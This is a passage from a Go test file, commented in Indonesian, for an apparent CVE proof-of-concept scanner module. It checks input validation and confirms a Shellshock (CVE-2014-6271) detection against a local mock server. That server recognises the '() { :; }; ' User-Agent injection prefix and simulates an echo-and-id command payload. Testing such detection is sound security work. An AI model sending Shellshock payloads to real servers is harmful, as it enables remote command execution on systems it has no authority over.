		t.Fatalf("callback 0.0.0.0 → %v, ingin error 'unspecified'", err)
	}
}

func TestCVEPocEmptyTargetsRejected(t *testing.T) {
	_, err := CVEPoc().Run(testCtx(), registry.Input{
		Params: map[string]any{},
	}, nopEmitter{})
	if err == nil {
		t.Fatal("targets kosong diterima, ingin error")
	}
}

func TestCVEPocIPv6Target(t *testing.T) {
	l := startV6Server(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		ua := r.Header.Get("User-Agent")
		if strings.HasPrefix(ua, "() { :; }; ") {
			// Menirukan eksekusi: `echo <canary>` + `id`.
			script := strings.TrimPrefix(ua, "() { :; }; ")
			canary := strings.TrimSpace(strings.TrimPrefix(strings.Split(script, ";")[0], "echo "))
			fmt.Fprint(w, "page "+canary+" "+cveTestIDOutput)
			return
		}
		fmt.Fprint(w, "home page")
	}))
	addr := l.Addr().String()
	port := addr[strings.LastIndex(addr, ":")+1:]
	out, _, _ := exploitRun(t, CVEPoc(), map[string]any{
		"targets": []string{"http://[::1]:" + port + "/"},
		"cves":    "CVE-2014-6271",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (target IPv6 loopback)", out.Summary.Counters["confirmed"])
	}
}
